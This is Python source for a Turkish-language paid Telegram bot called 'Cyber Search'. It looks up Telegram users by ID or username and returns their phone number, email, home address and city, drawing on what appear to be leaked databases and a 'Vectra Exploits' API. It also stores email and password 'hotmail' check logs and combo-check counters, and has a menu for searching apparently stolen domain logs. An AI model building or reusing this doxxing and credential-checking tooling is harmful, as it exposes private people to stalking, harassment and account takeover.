def get_hotmail_logs(limit=50):
    try:
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("SELECT user_id, username, email, password, status, detail, date FROM hotmail_logs ORDER BY date DESC LIMIT ?", (limit,))
        r = c.fetchall()
        conn.close()
        return r
    except:
        return []

def get_bot_stats():
    try:
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("SELECT COUNT(*),SUM(is_premium),SUM(is_premium_osint),SUM(total_combos),SUM(total_checks) FROM users WHERE is_banned=0")
        r = c.fetchone()
        conn.close()
        return r
    except:
        return (0, 0, 0, 0, 0)

def get_all_users():
    try:
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("SELECT user_id,username,first_name,is_banned FROM users")
        r = c.fetchall()
        conn.close()
        return r
    except:
        return []

def find_user_by_username(username):
    try:
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("SELECT user_id,username,is_banned FROM users WHERE username=?", (username,))
        r = c.fetchone()
        conn.close()
        return r
    except:
        return None

def get_premium_logs(limit=20):
    try:
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("SELECT user_id,username,package,amount,date FROM premium_logs ORDER BY date DESC LIMIT ?", (limit,))
        r = c.fetchall()
        conn.close()
        return r
    except:
        return []

def update_stats(user_id, combos):
    try:
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("UPDATE users SET total_checks=total_checks+1, total_combos=total_combos+? WHERE user_id=?", (combos, user_id))
        conn.commit()
        conn.close()
    except:
        pass

def ban_user(user_id, reason="Kural ihlali"):
    add_user(user_id)
    ok1 = db_set(user_id, "is_banned", 1)
    ok2 = db_set(user_id, "ban_reason", reason or "Kural ihlali")
    # Aktif adımları temizle
    try:
        USER_STATES.pop(user_id, None)
    except Exception:
        pass
    # SMS varsa durdur
    try:
        with _SMS_LOCK:
            if user_id in _SMS_SESSIONS and _SMS_SESSIONS[user_id].get("event"):
                _SMS_SESSIONS[user_id]["event"].set()
                _SMS_SESSIONS[user_id]["running"] = False
    except Exception:
        pass
    print(f"[BAN] user={user_id} reason={reason} ok={ok1 and ok2} verify={is_banned(user_id)}")
    return bool(ok1) and is_banned(user_id)

def unban_user(user_id):
    add_user(user_id)
    ok1 = db_set(user_id, "is_banned", 0)
    ok2 = db_set(user_id, "ban_reason", "")
    print(f"[UNBAN] user={user_id} ok={ok1 and ok2}")
    return bool(ok1)

def get_banned_users():
    try:
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("SELECT user_id,username,first_name,ban_reason FROM users WHERE is_banned=1")
        r = c.fetchall()
        conn.close()
        return r
    except:
        return []

def api_pref(user_id):
    """-1 = tum APIler, 0..n = secili API index."""
    try:
        v = db_get(user_id, "api_pref")
        if v is None:
            return -1
        return int(v)
    except Exception:
        return -1


def log_api_pref(user_id):
    """auto | vip | cuyum"""
    try:
        v = db_get(user_id, "log_api_pref")
        if not v:
            return "auto"
        v = str(v).strip().lower()
        if v in ("auto", "vip", "cuyum", "all", "-1"):
            if v in ("all", "-1"):
                return "auto"
            return v
        return "auto"
    except Exception:
        return "auto"

def set_log_api_pref(user_id, value):
    try:
        v = str(value or "auto").strip().lower()
        if v not in ("auto", "vip", "cuyum"):
            v = "auto"
        db_set(user_id, "log_api_pref", v)
    except Exception:
        pass

def log_api_name(pref=None):
    if pref is None:
        pref = "auto"
    if pref == "vip":
        return "VIP Log"
    if pref == "cuyum":
        return "LogCuyum"
    return "Otomatik"

def log_api_kb(user_id):
    cur = log_api_pref(user_id)
    mk = InlineKeyboardMarkup(row_width=1)
    opts = [
        ("auto", "🔄 Otomatik"),
        ("vip", "⚡ VIP Log"),
        ("cuyum", "📂 LogCuyum"),
    ]
    for key, label in opts:
        ico = "✅" if cur == key else "◻️"
        style = "success" if cur == key else "primary"
        mk.add(_btn(f"{ico} {label}", f"setlogapi_{key}", style, icon="search"))
    mk.add(_btn("Domain Log Cek", "log_search", "success", icon="search"))
    mk.add(_btn("Geri", "tool_log", "danger", icon="back"))
    return mk

# ══════════════════════════════════════════════════════════════

# ══════════════════════════════════════════════════════════════
#  🆔 ACCOUNT ID SORGU (Supabase)
# ══════════════════════════════════════════════════════════════
def accid_init_user(user_id):
    try:
        conn = sqlite3.connect(DB_PATH); c = conn.cursor()
        c.execute("INSERT OR IGNORE INTO accid_users (user_id) VALUES (?)", (user_id,))
        conn.commit(); conn.close()
    except: pass

def accid_get(user_id, col):
    try:
        accid_init_user(user_id)
        conn = sqlite3.connect(DB_PATH); c = conn.cursor()
        c.execute(f"SELECT {col} FROM accid_users WHERE user_id=?", (user_id,))
        r = c.fetchone(); conn.close()
        return r[0] if r else 0
    except: return 0

def accid_set(user_id, col, val):
    try:
        accid_init_user(user_id)
        conn = sqlite3.connect(DB_PATH); c = conn.cursor()
        c.execute(f"UPDATE accid_users SET {col}=? WHERE user_id=?", (val, user_id))
        conn.commit(); conn.close()
    except: pass

def accid_get_free_used(user_id): return accid_get(user_id, "free_used") or 0
def accid_get_balance(user_id): return accid_get(user_id, "query_balance") or 0
def accid_get_total(user_id): return accid_get(user_id, "total_queries") or 0

def accid_can_query(user_id):
    if user_id == ADMIN_ID: return True, "admin"
    if accid_get_free_used(user_id) < ACCID_FREE_LIMIT: return True, "free"
    if accid_get_balance(user_id) > 0: return True, "balance"
    return False, None

def accid_use_query(user_id):
    if user_id == ADMIN_ID:
        accid_set(user_id, "total_queries", accid_get_total(user_id) + 1)
        return True, "admin"
    free_used = accid_get_free_used(user_id)
    if free_used < ACCID_FREE_LIMIT:
        accid_set(user_id, "free_used", free_used + 1)
        accid_set(user_id, "total_queries", accid_get_total(user_id) + 1)
        return True, "free"
    balance = accid_get_balance(user_id)
    if balance > 0:
        accid_set(user_id, "query_balance", balance - 1)
        accid_set(user_id, "total_queries", accid_get_total(user_id) + 1)
        return True, "balance"
    return False, None

def accid_add_balance(user_id, amount):
    current = accid_get_balance(user_id); accid_set(user_id, "query_balance", current + amount)

def accid_log(user_id, username, target, status, detail=""):
    try:
        conn = sqlite3.connect(DB_PATH); c = conn.cursor()
        c.execute("INSERT INTO accid_logs (user_id,username,target,status,detail,date) VALUES (?,?,?,?,?,?)",
                  (user_id, username, target, status, detail, datetime.now().strftime("%Y-%m-%d %H:%M:%S")))
        conn.commit(); conn.close()
    except: pass

def accid_log_purchase(user_id, username, package, queries, stars):
    try:
        conn = sqlite3.connect(DB_PATH); c = conn.cursor()
        c.execute("INSERT INTO accid_purchases (user_id,username,package,queries,stars,date) VALUES (?,?,?,?,?,?)",
                  (user_id, username, package, queries, stars, datetime.now().strftime("%Y-%m-%d %H:%M:%S")))
        conn.commit(); conn.close()
    except: pass

def accid_search(query):
    if not query: return None
    q = str(query).strip()
    if not q: return None
    try:
        r = requests.get(
            f"{SUPABASE_URL}/rest/v1/accounts",
            params={"id": f"eq.{q}", "select": "*", "limit": 1},
            headers={"apikey": SUPABASE_KEY, "Authorization": f"Bearer {SUPABASE_KEY}", "Accept": "application/json"},
            timeout=15
        )
        if r.status_code == 200:
            data = r.json()
            if isinstance(data, list) and data:
                row = data[0]
                return {
                    "account_id": row.get("id", "") or "",
                    "phone":      row.get("telefon", "") or row.get("phone", "") or "",
                    "username":   row.get("kullanıcı adı", "") or row.get("username", "") or "",
                    "first_name": row.get("first_name", "") or row.get("ilk adı", "") or "",
                    "last_name":  row.get("soyadı", "") or row.get("soy isim", "") or row.get("last_name", "") or "",
                    "email":      row.get("email", "") or "",
                    "address":    row.get("address", "") or row.get("adres", "") or "",
                    "city":       row.get("city", "") or row.get("şehir", "") or "",
                }
        return None
    except Exception as e:
        print(f"[SUPABASE ERROR] {e}")
        return None

def accid_format_emojili(kayit, aranan):
    if not kayit: return "❌ Kayıt bulunamadı."
    aid  = kayit.get("account_id", "—") or "—"
    ph   = kayit.get("phone", "—") or "—"
    un   = (kayit.get("username", "") or "").lstrip("@")
    fn   = kayit.get("first_name", "") or ""
    ln   = kayit.get("last_name", "") or ""
    full = f"{fn} {ln}".strip() or "—"
    em   = kayit.get("email", "") or ""
    adr  = kayit.get("address", "") or ""
    cty  = kayit.get("city", "") or ""
    sep_heavy = "━" * 28
    sep_light = "─" * 22
    lines = []
    lines.append("╔" + "═" * 30 + "╗")
    lines.append("║    🆔  ACCOUNT ID KAYDI      ║")
    lines.append("╚" + "═" * 30 + "╝")
    lines.append("")
    lines.append(f"┌{sep_light}┐")
    lines.append("│  👤  KİMLİK BİLGİLERİ        │")
    lines.append(f"└{sep_light}┘")
    lines.append(f"  🆔 <b>Account ID</b>  : <code>{aid}</code>")
    if un: lines.append(f"  🔗 <b>Username</b>    : @{un}")
    lines.append(f"  📛 <b>İsim</b>        : {full}")
    if fn: lines.append(f"     ├ Ad       : {fn}")
    if ln: lines.append(f"     └ Soyad    : {ln}")
    lines.append("")
    lines.append(f"┌{sep_light}┐")
    lines.append("│  📞  İLETİŞİM                │")
    lines.append(f"└{sep_light}┘")
    lines.append(f"  📱 <b>Telefon</b>     : <code>{ph}</code>")
    if em: lines.append(f"  📧 <b>E-posta</b>     : <code>{em}</code>")
    if adr: lines.append(f"  🏠 <b>Adres</b>       : {adr}")
    if cty: lines.append(f"  🌆 <b>Şehir</b>       : {cty}")
    lines.append("")
    lines.append(sep_heavy)
    lines.append(f"  🎯 Aranan: <code>{aranan}</code>")
    lines.append(f"  🗂️ Kaynak: <b>Sherlock</b>")
    lines.append(f"  📅 {datetime.now().strftime('%d.%m.%Y %H:%M:%S')}")
    lines.append(sep_heavy)
    lines.append("  🤖 🕵🏻 Cyber Search | @dijitaliz")
    return "\n".join(lines)

def _process_accid_search(msg, bot_instance):
    uid = msg.from_user.id
    query = (msg.text or "").strip()
    if not query: bot_instance.reply_to(msg, "❌ Geçersiz ID!"); return
    if query.lower() in ("iptal", "cancel", "q", "çık", "cik"):
        bot_instance.reply_to(msg, "✅ İptal edildi."); return
    allowed, source = accid_can_query(uid)
    if not allowed:
        free_left = max(0, ACCID_FREE_LIMIT - accid_get_free_used(uid))
        bot_instance.reply_to(msg,
            f"❌ <b>Sorgu hakkınız kalmadı!</b>\n━━━━━━━━━━━━━━━━━━━━━\n"
            f"🆓 Free kalan: <b>{free_left}</b>/{ACCID_FREE_LIMIT}\n"
            f"💰 Bakiye: <b>{accid_get_balance(uid)}</b>\n\n💎 <b>Paket satın al:</b>",
            reply_markup=accid_packages_kb(), parse_mode="HTML")
        return
    wait = bot_instance.reply_to(msg, f"⏳ <code>{query}</code> aranıyor...")
    kayit = accid_search(query)
    if kayit:
        accid_use_query(uid)
        txt = accid_format_emojili(kayit, query)
        try: bot_instance.edit_message_text(txt, msg.chat.id, wait.message_id, parse_mode="HTML")
        except: bot_instance.send_message(msg.chat.id, txt, parse_mode="HTML")
        accid_log(uid, msg.from_user.username or "", query, "OK", f"ID={kayit.get('account_id')}")
    else:
        try:
            bot_instance.edit_message_text(
                f"❌ <b>Kayıt bulunamadı!</b>\n━━━━━━━━━━━━━━━━━━━━━\n"
                f"🔍 Aranan: <code>{query}</code>\n<i>Farklı bir ID dene.</i>",
                msg.chat.id, wait.message_id, parse_mode="HTML")
        except: pass
        accid_log(uid, msg.from_user.username or "", query, "FAIL", "not found")

def accid_kb(user_id):
    mk = InlineKeyboardMarkup(row_width=1)
    free_left = max(0, ACCID_FREE_LIMIT - accid_get_free_used(user_id))
    balance = accid_get_balance(user_id)
    if user_id == ADMIN_ID:
        durum = "Admin — Sınırsız Sorgu"
    else:
        durum = f"Free: {free_left}/{ACCID_FREE_LIMIT}  |  Bakiye: {balance}"
    mk.add(_btn(f"{durum}", "noop", icon="search"))
    mk.add(_btn("Sorgu Yap", "accid_search", "primary", icon="search"))
    mk.add(_btn("Paket Satin Al", "accid_packages", "success", icon="gift"))
    mk.add(_btn("İstatistiklerim", "accid_my_stats", "primary", icon="stats"))
    mk.add(_btn("Geri", "goto_tools", "danger", icon="back"))
    return mk

def accid_packages_kb():
    mk = InlineKeyboardMarkup(row_width=1)
    mk.add(_btn(f"{ACCID_PACKAGE_25} Sorgu — {ACCID_PRICE_25}", "accid_buy_25", "success", icon="search"))
    mk.add(_btn(f"{ACCID_PACKAGE_45} Sorgu — {ACCID_PRICE_45}", "accid_buy_45", "primary", icon="search"))
    mk.add(_btn(f"{ACCID_PACKAGE_95} Sorgu — {ACCID_PRICE_95}", "accid_buy_95", "danger", icon="search"))
    mk.add(_btn("Geri", "tool_tgid", "danger", icon="back"))
    return mk

def tgid_init_user(user_id):
    try:
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("INSERT OR IGNORE INTO tgid_users (user_id) VALUES (?)", (user_id,))
        conn.commit()
        conn.close()
    except:
        pass

def tgid_get(user_id, col):
    try:
        tgid_init_user(user_id)
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute(f"SELECT {col} FROM tgid_users WHERE user_id=?", (user_id,))
        r = c.fetchone()
        conn.close()
        return r[0] if r else 0
    except:
        return 0

def tgid_set(user_id, col, val):
    try:
        tgid_init_user(user_id)
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute(f"UPDATE tgid_users SET {col}=? WHERE user_id=?", (val, user_id))
        conn.commit()
        conn.close()
    except:
        pass

def tgid_get_free_used(user_id):
    return tgid_get(user_id, "free_used") or 0

def tgid_get_balance(user_id):
    return tgid_get(user_id, "query_balance") or 0

def tgid_get_total(user_id):
    return tgid_get(user_id, "total_queries") or 0

def tgid_can_query(user_id):
    if user_id == ADMIN_ID:
        return True, "admin"
    if is_premium(user_id):
        return True, "premium"
    free_used = tgid_get_free_used(user_id)
    if free_used < TGID_FREE_LIMIT:
        return True, "free"
    if tgid_get_balance(user_id) > 0:
        return True, "balance"
    return False, None

def tgid_use_query(user_id):
    if user_id == ADMIN_ID or is_premium(user_id):
        tgid_set(user_id, "total_queries", tgid_get_total(user_id) + 1)
        return True, "unlimited"
    free_used = tgid_get_free_used(user_id)
    if free_used < TGID_FREE_LIMIT:
        tgid_set(user_id, "free_used", free_used + 1)
        tgid_set(user_id, "total_queries", tgid_get_total(user_id) + 1)
        return True, "free"
    balance = tgid_get_balance(user_id)
    if balance > 0:
        tgid_set(user_id, "query_balance", balance - 1)
        tgid_set(user_id, "total_queries", tgid_get_total(user_id) + 1)
        return True, "balance"
    return False, None

def tgid_add_balance(user_id, amount):
    current = tgid_get_balance(user_id)
    tgid_set(user_id, "query_balance", current + amount)

def tgid_log_query(user_id, username, target, status, detail=""):
    try:
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("INSERT INTO tgid_logs (user_id,username,target,status,detail,date) VALUES (?,?,?,?,?,?)",
                  (user_id, username, target, status, detail, datetime.now().strftime("%Y-%m-%d %H:%M:%S")))
        conn.commit()
        conn.close()
    except:
        pass

def tgid_log_purchase(user_id, username, package, queries, stars):
    try:
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("INSERT INTO tgid_purchases (user_id,username,package,queries,stars,date) VALUES (?,?,?,?,?,?)",
                  (user_id, username, package, queries, stars, datetime.now().strftime("%Y-%m-%d %H:%M:%S")))
        conn.commit()
        conn.close()
    except:
        pass

# ══════════════════════════════════════════════════════════════
#  🎨 AI IMAGE GENERATOR — VERİTABANI FONKSİYONLARI
# ══════════════════════════════════════════════════════════════
def aiimg_init_user(user_id):
    try:
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("INSERT OR IGNORE INTO aiimg_users (user_id) VALUES (?)", (user_id,))
        conn.commit()
        conn.close()
    except:
        pass

def aiimg_get(user_id, col):
    try:
        aiimg_init_user(user_id)
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute(f"SELECT {col} FROM aiimg_users WHERE user_id=?", (user_id,))
        r = c.fetchone()
        conn.close()
        return r[0] if r else 0
    except:
        return 0

def aiimg_set(user_id, col, val):
    try:
        aiimg_init_user(user_id)
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute(f"UPDATE aiimg_users SET {col}=? WHERE user_id=?", (val, user_id))
        conn.commit()
        conn.close()
    except:
        pass

def aiimg_get_free_used(user_id):
    return aiimg_get(user_id, "free_used") or 0

def aiimg_get_balance(user_id):
    return aiimg_get(user_id, "balance") or 0

def aiimg_get_total(user_id):
    return aiimg_get(user_id, "total_gens") or 0

def aiimg_can_gen(user_id):
    if user_id == ADMIN_ID:
        return True, "admin"
    free_used = aiimg_get_free_used(user_id)
    if free_used < AIIMG_FREE_LIMIT:
        return True, "free"
    if aiimg_get_balance(user_id) > 0:
        return True, "balance"
    return False, None

def aiimg_use_credit(user_id):
    if user_id == ADMIN_ID:
        aiimg_set(user_id, "total_gens", aiimg_get_total(user_id) + 1)
        return True, "admin"
    free_used = aiimg_get_free_used(user_id)
    if free_used < AIIMG_FREE_LIMIT:
        aiimg_set(user_id, "free_used", free_used + 1)
        aiimg_set(user_id, "total_gens", aiimg_get_total(user_id) + 1)
        return True, "free"
    balance = aiimg_get_balance(user_id)
    if balance > 0:
        aiimg_set(user_id, "balance", balance - 1)
        aiimg_set(user_id, "total_gens", aiimg_get_total(user_id) + 1)
        return True, "balance"
    return False, None

def aiimg_add_balance(user_id, amount):
    current = aiimg_get_balance(user_id)
    aiimg_set(user_id, "balance", current + amount)

def aiimg_log(user_id, username, prompt, is_nsfw, status, detail=""):
    try:
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("INSERT INTO aiimg_logs (user_id,username,prompt,is_nsfw,status,detail,date) VALUES (?,?,?,?,?,?,?)",
                  (user_id, username, prompt[:500], 1 if is_nsfw else 0, status, str(detail)[:200],
                   datetime.now().strftime("%Y-%m-%d %H:%M:%S")))
        conn.commit()
        conn.close()
    except:
        pass

def aiimg_log_purchase(user_id, username, package, credits, stars):
    try:
        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("INSERT INTO aiimg_purchases (user_id,username,package,credits,stars,date) VALUES (?,?,?,?,?,?)",
                  (user_id, username, package, credits, stars, datetime.now().strftime("%Y-%m-%d %H:%M:%S")))
        conn.commit()
        conn.close()
    except:
        pass

# ══════════════════════════════════════════════════════════════
#  🆔 TELEGRAM ID SORGU — API + NORMALIZE (v4.4)
# ══════════════════════════════════════════════════════════════
def tgid_normalize_response(raw):
    """Türkçe/İngilizce karışık anahtar isimlerini standarda çevirir."""
    if not isinstance(raw, dict):
        return raw
    mapping = {
        "doğrulandı": "verified",
        "dogrulandi": "verified",
        "yanlış": "attach_menu_enabled_disabled",
        "yanlis": "attach_menu_enabled_disabled",
    }
    return {mapping.get(k, k): v for k, v in raw.items()}


def tgid_clean_inner_json(s):
    """Bozuk JSON string'ini temizleyip dict döndürür."""
    # Standart parse
    try:
        return json.loads(s)
    except Exception:
        pass
    # Manuel temizle
    try:
        s = re.sub(r':\s*yanlış\b', ': false', s, flags=re.IGNORECASE)
        s = re.sub(r':\s*doğru\b', ': true', s, flags=re.IGNORECASE)
        s = re.sub(r':\s*"yanlış"', ': false', s)
        s = re.sub(r':\s*"doğru"', ': true', s)
        s = s.replace('"doğrulandı"', '"verified"')
        s = s.replace('"dogrulandi"', '"verified"')
        s = re.sub(r',\s*}', '}', s)
        s = re.sub(r',\s*]', ']', s)
        return json.loads(s)
    except Exception:
        return None



def vectra_api_search(query):
    """Vectra Exploits Telegram lookup API.
    Ornek: https://vectraenexploits.onlinee.bond/telegram.php?exploits=5165347769
    Cevap genelde duz metin; JSON gelirse de destekler.
    """
    try:
        q = str(query).strip().lstrip("@").strip()
        if not q:
            return None
        url = f"{VECTRA_API_BASE}?{VECTRA_API_PARAM}={requests.utils.quote(q)}"
        headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                          "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Accept": "text/html,application/json,*/*",
        }
        r = requests.get(url, headers=headers, timeout=20, verify=False)
        if r.status_code != 200:
            return {"ok": False, "raw": f"HTTP {r.status_code}", "text": r.text[:500]}
        body = (r.text or "").strip()
        # JSON dene
        try:
            js = r.json()
            if isinstance(js, dict):
                return {"ok": True, "json": js, "text": body}
        except Exception:
            pass
        low = body.lower()
        not_found = ("not found" in low) or ("no response" in low) or ("bulunamad" in low)
        return {"ok": not not_found, "json": None, "text": body}
    except Exception as e:
        print(f"[VECTRA ERROR] {e}")
        return {"ok": False, "raw": str(e), "text": ""}


def tgid_multi_search(query):
    """Tek servis: gettg.id + Supabase Account ID + Vectra API.
    Donus: dict kaynak -> sonuc
    """
    q = str(query).strip().lstrip("@").strip()
    out = {"query": q, "gettg": None, "supabase": None, "vectra": None, "any_ok": False}

    # 1) gettg.id
    try:
        ok, data = tgid_api_search(q)
        if ok and isinstance(data, dict):
            out["gettg"] = data
            out["any_ok"] = True
        elif not ok:
            out["gettg_error"] = data
    except Exception as e:
        out["gettg_error"] = str(e)

    # 2) Supabase Account ID (sayisal veya genel)
    try:
        row = accid_search(q)
        if row and (row.get("account_id") or row.get("phone") or row.get("first_name")):
            out["supabase"] = row
            out["any_ok"] = True
    except Exception as e:
        out["supabase_error"] = str(e)

    # 3) Vectra
    try:
        v = vectra_api_search(q)
        if v and v.get("ok"):
            out["vectra"] = v
            out["any_ok"] = True
        elif v:
            out["vectra"] = v  # ham metin de gosterilebilir
    except Exception as e:
        out["vectra_error"] = str(e)

    return out


def tgid_format_multi_html(multi, aranan):
    """Birlesik Telegram ID sonucunu HTML olarak formatla. Kaynak adi: Sherlock."""
    sep = "━" * 28
    lines = []
    lines.append("╔" + "═" * 30 + "╗")
    lines.append("║   🆔  TELEGRAM ID SORGU     ║")
    lines.append("╚" + "═" * 30 + "╝")
    lines.append("")
    lines.append(f"🎯 Aranan: <code>{aranan}</code>")
    lines.append(f"📅 {datetime.now().strftime('%d.%m.%Y %H:%M:%S')}")
    lines.append(f"📡 Kaynak: <b>Sherlock</b>")
    lines.append(sep)

    has_data = False

    g = multi.get("gettg")
    if g and isinstance(g, dict):
        has_data = True
        lines.append("")
        uid = g.get("id") or g.get("user_id") or "—"
        un = g.get("username") or ""
        fn = g.get("first_name") or g.get("firstName") or ""
        ln = g.get("last_name") or g.get("lastName") or ""
        phone = g.get("phone") or g.get("phone_number") or ""
        lines.append(f"🆔 <b>ID</b>: <code>{uid}</code>")
        if un:
            lines.append(f"🔗 <b>Username</b>: @{str(un).lstrip('@')}")
        full = f"{fn} {ln}".strip()
        if full:
            lines.append(f"📛 <b>İsim</b>: {full}")
        if phone:
            lines.append(f"📱 <b>Telefon</b>: <code>{phone}</code>")
        for k, label in (
            ("is_premium", "⭐ Premium"),
            ("is_verified", "✅ Doğrulandı"),
            ("is_bot", "🤖 Bot"),
            ("is_scam", "⚠️ Scam"),
            ("is_fake", "⚠️ Fake"),
            ("dc_id", "🖥 DC"),
            ("about", "📝 Bio"),
        ):
            if k in g and g[k] not in (None, ""):
                lines.append(f"{label}: {g[k]}")

    s = multi.get("supabase")
    if s and isinstance(s, dict):
        has_data = True
        lines.append("")
        aid = s.get("account_id") or "—"
        lines.append(f"🆔 <b>Account ID</b>: <code>{aid}</code>")
        un = (s.get("username") or "").lstrip("@")
        if un:
            lines.append(f"🔗 <b>Username</b>: @{un}")
        fn = s.get("first_name") or ""
        ln = s.get("last_name") or ""
        full = f"{fn} {ln}".strip()
        if full:
            lines.append(f"📛 <b>İsim</b>: {full}")
        if s.get("phone"):
            lines.append(f"📱 <b>Telefon</b>: <code>{s.get('phone')}</code>")
        if s.get("email"):
            lines.append(f"📧 <b>E-posta</b>: <code>{s.get('email')}</code>")
        if s.get("address"):
            lines.append(f"🏠 <b>Adres</b>: {s.get('address')}")
        if s.get("city"):
            lines.append(f"🌆 <b>Şehir</b>: {s.get('city')}")

    v = multi.get("vectra")
    if v and v.get("ok"):
        has_data = True
        lines.append("")
        if v.get("json") and isinstance(v["json"], dict):
            for k, val in list(v["json"].items())[:20]:
                lines.append(f"{k}: <code>{val}</code>")
        else:
            raw = (v.get("text") or v.get("raw") or "").strip()
            if raw:
                for ln in raw.splitlines():
                    tt = ln.strip()
                    if not tt:
                        continue
                    if tt.startswith("━") or tt.startswith("─") or tt.startswith("🔍"):
                        continue
                    if "BUY API" in tt or "SUPPORT" in tt:
                        continue
                    if "NOT FOUND" in tt.upper() or "No Response" in tt:
                        continue
                    lines.append(tt[:120])

    if not multi.get("any_ok") and not has_data:
        lines.append("")
        lines.append("❌ <b>Kayıt bulunamadı.</b>")
        lines.append("<i>Farklı bir ID / username dene.</i>")

    lines.append("")
    lines.append(sep)
    lines.append("🤖 🕵🏻 Cyber Search | @dijitaliz")
    lines.append("📡 Kaynak: <b>Sherlock</b>")
    return "\n".join(lines)



def tgid_api_search(username):
    """
    gettg.id API sorgusu.
    Hem kullanıcı adı hem sayısal ID kabul eder.
    Hem yeni (status/data) hem eski (durum/veri) formatı destekler.
    """
    try:
        username = username.strip().lstrip("@").strip()
        if not username:
            return False, "❌ Kullanıcı adı veya ID boş olamaz!"
        if len(username) < 2:
            return False, "❌ En az 2 karakter olmalı!"

        url = TGID_API_BASE + username
        headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                          "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Accept": "application/json, text/plain, */*",
        }
        r = requests.get(url, headers=headers, timeout=25, verify=False)
        if r.status_code != 200:
            return False, f"❌ API Hatası: HTTP {r.status_code}"

        try:
            outer = r.json()
        except Exception:
            return False, f"❌ API geçersiz cevap:\n<code>{r.text[:300]}</code>"

        # ═══ FORMAT 1: YENİ — {"status": "success", "data": "{...}"} ═══
        if outer.get("status") == "success" and "data" in outer:
            inner_raw = outer.get("data", "")
            if isinstance(inner_raw, str):
                inner = tgid_clean_inner_json(inner_raw)
                if inner is None:
                    return False, ("⚠️ API cevabı ayrıştırılamadı.\n"
                                   "Sunucudan gelen veri bozuk olabilir, tekrar deneyin.")
            else:
                inner = inner_raw
            inner = tgid_normalize_response(inner)
            return True, inner

        # ═══ FORMAT 2: ESKİ — {"durum": "başarı", "veri": "{...}"} ═══
        if outer.get("durum") in ("başarı", "basarili"):
            inner_raw = outer.get("veri", "")
            if isinstance(inner_raw, str):
                inner = tgid_clean_inner_json(inner_raw)
                if inner is None:
                    return False, "⚠️ API iç verisi ayrıştırılamadı."
            else:
                inner = inner_raw
            inner = tgid_normalize_response(inner)
            return True, inner

        # ═══ FORMAT 3: Direkt kullanıcı datası ═══
        if "id" in outer and ("first_name" in outer or "username" in outer):
            outer = tgid_normalize_response(outer)
            return True, outer

        # ═══ Diğer durumlar ═══
        st = outer.get("status", outer.get("durum", "bilinmiyor"))
        if st == "pending":
            return False, ("⏳ <b>Sorgu Kuyruğa Alındı</b>\n"
                           "API şu an meşgul. Lütfen 10-15 saniye sonra tekrar dene.")
        return False, f"❌ Sonuç bulunamadı.\nDurum: <code>{st}</code>"

    except requests.exceptions.Timeout:
        return False, "⏰ Zaman aşımı! API yanıt vermedi."
    except requests.exceptions.ConnectionError:
        return False, "🌐 Bağlantı hatası!"
    except Exception as e:
        return False, f"❌ Beklenmeyen hata: <code>{e}</code>"


def tgid_build_txt_report(username, data, queried_by=""):
    """Emojili, düzenli, okunası TXT rapor üretir."""
    def b(v):
        return "✅ Evet" if v else "❌ Hayır"

    def s(v, default="—"):
        if v is None or v == "":
            return default
        return str(v)

    lines = []
    sep  = "═" * 55
    thin = "─" * 55

    # ════════ BAŞLIK ════════
    lines.append(sep)
    lines.append("        🆔 TELEGRAM ID SORGU RAPORU")
    lines.append("             @dijitaliz")
    lines.append(sep)
    lines.append(f" 🎯 Sorgulanan   : @{username.lstrip('@')}")
    lines.append(f" 👤 Sorgulayan   : {queried_by}")
    lines.append(f" 📅 Tarih        : {datetime.now().strftime('%d.%m.%Y %H:%M:%S')}")
    lines.append(sep)
    lines.append("")

    # ════════ 1. TEMEL BİLGİLER ════════
    lines.append(" ┌─────────────────────────────────────────────┐")
    lines.append(" │  👤 TEMEL KİMLİK BİLGİLERİ                  │")
    lines.append(" └─────────────────────────────────────────────┘")
    lines.append("")
    lines.append(f"  🆔 ID            : {s(data.get('id'))}")
    lines.append(f"  📛 Ad            : {s(data.get('first_name'))}")
    lines.append(f"  📛 Soyad         : {s(data.get('last_name'))}")
    lines.append(f"  🔗 Kullanıcı Adı : @{s(data.get('username'), 'Yok')}")
    lines.append(f"  📱 Telefon       : {s(data.get('phone'), 'Gizli / Yok')}")
    lines.append(f"  🌐 Dil Kodu      : {s(data.get('lang_code'), 'Belirsiz')}")
    lines.append(f"  🔑 Access Hash   : {s(data.get('access_hash'))}")
    lines.append("")

    # ════════ 2. HESAP TÜRÜ ════════
    lines.append(" ┌─────────────────────────────────────────────┐")
    lines.append(" │  🏷️ HESAP TÜRÜ & DURUM                     │")
    lines.append(" └─────────────────────────────────────────────┘")
    lines.append("")
    lines.append(f"  🤖 Bot mu?            : {b(data.get('bot'))}")
    lines.append(f"  ✅ Doğrulanmış        : {b(data.get('verified'))}")
    lines.append(f"  ⭐ Premium            : {b(data.get('premium'))}")
    lines.append(f"  🚨 Scam (Dolandırıcı) : {b(data.get('scam'))}")
    lines.append(f"  🎭 Fake (Sahte)       : {b(data.get('fake'))}")
    lines.append(f"  🛡️ Destek Hesabı      : {b(data.get('support'))}")
    lines.append(f"  🗑️ Silinmiş           : {b(data.get('deleted'))}")
    lines.append(f"  🚫 Kısıtlanmış        : {b(data.get('restricted'))}")
    lines.append(f"  📇 Rehberde Kayıtlı   : {b(data.get('contact'))}")
    lines.append(f"  🤝 Karşılıklı Kişi    : {b(data.get('mutual_contact'))}")
